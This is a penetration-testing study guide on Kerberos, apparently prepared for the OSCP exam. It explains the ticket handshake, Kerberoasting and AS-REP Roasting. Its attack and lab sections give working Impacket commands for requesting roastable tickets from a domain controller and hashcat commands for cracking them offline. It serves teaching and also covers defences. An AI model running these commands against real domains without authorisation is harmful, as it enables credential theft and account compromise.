# Kerberos Authentication Protocol

> **Difficulty:** Intermediate  
> **Prerequisites:** [07 - Lightweight Directory Access Protocol (LDAP)](07-ldap.md)  
> **Estimated Study Time:** 3 hours  
> **OSCP Relevance:** Critical (The primary authentication protocol for Active Directory and high-point exam attacks)

---

## Learning Objectives
- [ ] Understand the Kerberos authentication handshake (AS-REQ, AS-REP, TGS-REQ, TGS-REP, AP-REQ).
- [ ] Define the roles of the KDC, TGT, TGS, and SPN.
- [ ] Grasp the conceptual mechanics of Kerberoasting and AS-REP Roasting.
- [ ] Troubleshoot Kerberos time synchronization errors.

---

## 1. What Is It?
Kerberos is a ticket-based authentication protocol designed to enable secure authentication over untrusted networks using secret-key cryptography. It operates primarily over TCP and UDP port 88. In Active Directory, Kerberos is the default authentication mechanism.

## 2. Why Does It Matter?
Kerberos attacks—specifically **Kerberoasting** and **AS-REP Roasting**—are among the most reliable, repeatable attack paths on the OSCP+ exam. They allow an attacker with standard domain access to extract password hashes for offline cracking without sending noisy brute-force traffic to the targets.

## 3. How Does It Work?
### The 5-Step Kerberos Handshake
```text
[ Client ]                   [ KDC / Domain Controller ]                  [ Target Service ]
    │                                     │                                      │
    │── 1. AS-REQ (Timestamp + User) ────>│                                      │
    │<─ 2. AS-REP (TGT encrypted by krbtgt) │                                    │
    │                                     │                                      │
    │── 3. TGS-REQ (TGT + Requested SPN) ─>│                                     │
    │<─ 4. TGS-REP (TGS encrypted by svc) │                                      │
    │                                     │                                      │
    │── 5. AP-REQ (Service Ticket) ─────────────────────────────────────────────>│
    │<── Mutual Auth / Session Established ──────────────────────────────────────│
```
1. **AS-REQ (Authentication Service Request)**: Client requests a Ticket Granting Ticket (TGT), encrypting a timestamp with their password hash (Pre-Authentication).
2. **AS-REP (Authentication Service Reply)**: KDC verifies the timestamp and returns the TGT (encrypted with the domain `krbtgt` account's secret).
3. **TGS-REQ (Ticket Granting Service Request)**: Client presents the TGT to request a service ticket for a target Service Principal Name (SPN).
4. **TGS-REP (Ticket Granting Service Reply)**: KDC returns a service ticket (TGS) encrypted with the target service account's password hash.
5. **AP-REQ (Application Request)**: Client presents the service ticket to the target service to authenticate.

## 4. Technical Deep Dive
### Why Kerberos Attacks Work
1. **Kerberoasting**: Any valid domain user can request a TGS for *any* service account with an SPN. Because the KDC encrypts the service ticket using the service account's password hash, the client receives this encrypted blob. The attacker extracts the blob and attacks it offline using Hashcat (`mode 13100`). The Domain Controller cannot detect this offline cracking.
2. **AS-REP Roasting**: If a user account has the attribute `DONT_REQ_PREAUTH` enabled, anyone can send an AS-REQ for that username without knowing their password. The KDC returns an AS-REP containing data encrypted with the user's password hash. The attacker cracks this hash offline using Hashcat (`mode 18200`).
3. **Time Synchronization**: Kerberos enforces a strict time skew tolerance (typically 5 minutes) to prevent replay attacks. If your attacker machine clock differs from the Domain Controller by more than 5 minutes, Kerberos authentication fails:
   ```bash
   # Sync clock with DC
   sudo rdate -n <dc_ip>
   # or
   sudo ntpdate <dc_ip>
   ```

## 5. Enumeration Perspective
Port 88 open indicates the host is an Active Directory Domain Controller. Verify Kerberos service availability and synchronize system time before conducting attacks.

## 6. Attack Perspective
Once valid domain user credentials are obtained:
```bash
# AS-REP Roasting with Impacket
GetNPUsers.py corp.local/ -usersfile users.txt -dc-ip 10.10.10.50 -request

# Kerberoasting with Impacket
GetUserSPNs.py corp.local/user:password -dc-ip 10.10.10.50 -request
```

## 7. Defensive Perspective
Enforce strong (25+ character) passwords or Group Managed Service Accounts (gMSA) for all service accounts. Disable DES and RC4 encryption; enforce AES-128/AES-256 Kerberos encryption. Require Kerberos pre-authentication on all domain accounts.

## 8. Real-World Example
A standard domain user requested a ticket for `MSSQLSvc/sql.corp.local:1433`. The returned ticket was encrypted with RC4. Extracting and cracking the hash with a standard wordlist (`rockyou.txt`) took 42 seconds, yielding administrative credentials for the SQL database.

## 9. Practical Lab Exercise
- **Objective**: Execute Kerberoasting against a target domain.
- **Procedure**:
  1. Synchronize time with the target DC:
     ```bash
     sudo rdate -n 10.10.10.50
     ```
  2. Request Kerberoastable tickets:
     ```bash
     impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.10.10.50 -request -outputfile kerb_hashes.txt
     ```
  3. Crack the hash offline:
     ```bash
     hashcat -m 13100 kerb_hashes.txt /usr/share/wordlists/rockyou.txt
     ```

## 10. Common Mistakes
- Failing to synchronize clock time with the DC, resulting in `KRB_AP_ERR_SKEW` errors.
- Confusing TGT (encrypted with `krbtgt`) with TGS (encrypted with the service account password).

## 11. Related Concepts
- [Common TCP & UDP Ports](03-tcp-udp-ports.md)
- [Lightweight Directory Access Protocol (LDAP)](07-ldap.md)
- [Kerberos Protocol & Attacks](../09-active-directory/04-kerberos.md)
- [Service Principal Names (SPNs) & Kerberoasting](../09-active-directory/05-spns.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
Kerberos attacks provide high-probability paths from low-privilege domain user to service account or domain administrator.
### Where does it appear during enumeration?
Port 88 on the Domain Controller.
### How could it become part of an attack path?
Kerberoasting extracts password hashes for offline cracking, granting administrative access to member servers.
### Which later OSCP topic depends on it?
Active Directory attacks, lateral movement, and domain compromise.

## 13. Key Takeaways
- Kerberoasting targets service accounts with SPNs (TGS tickets).
- AS-REP Roasting targets accounts without pre-authentication.
- Always sync system clock before Kerberos operations (`rdate -n <dc_ip>`).

## 14. Knowledge Check
1. Why does Kerberoasting not require administrative privileges?
2. What causes the Kerberos `KRB_AP_ERR_SKEW` error, and how is it resolved?

## Sources
- RFC 4120: The Kerberos Network Authentication Service (V5).
- Microsoft Docs: Kerberos Authentication Overview.
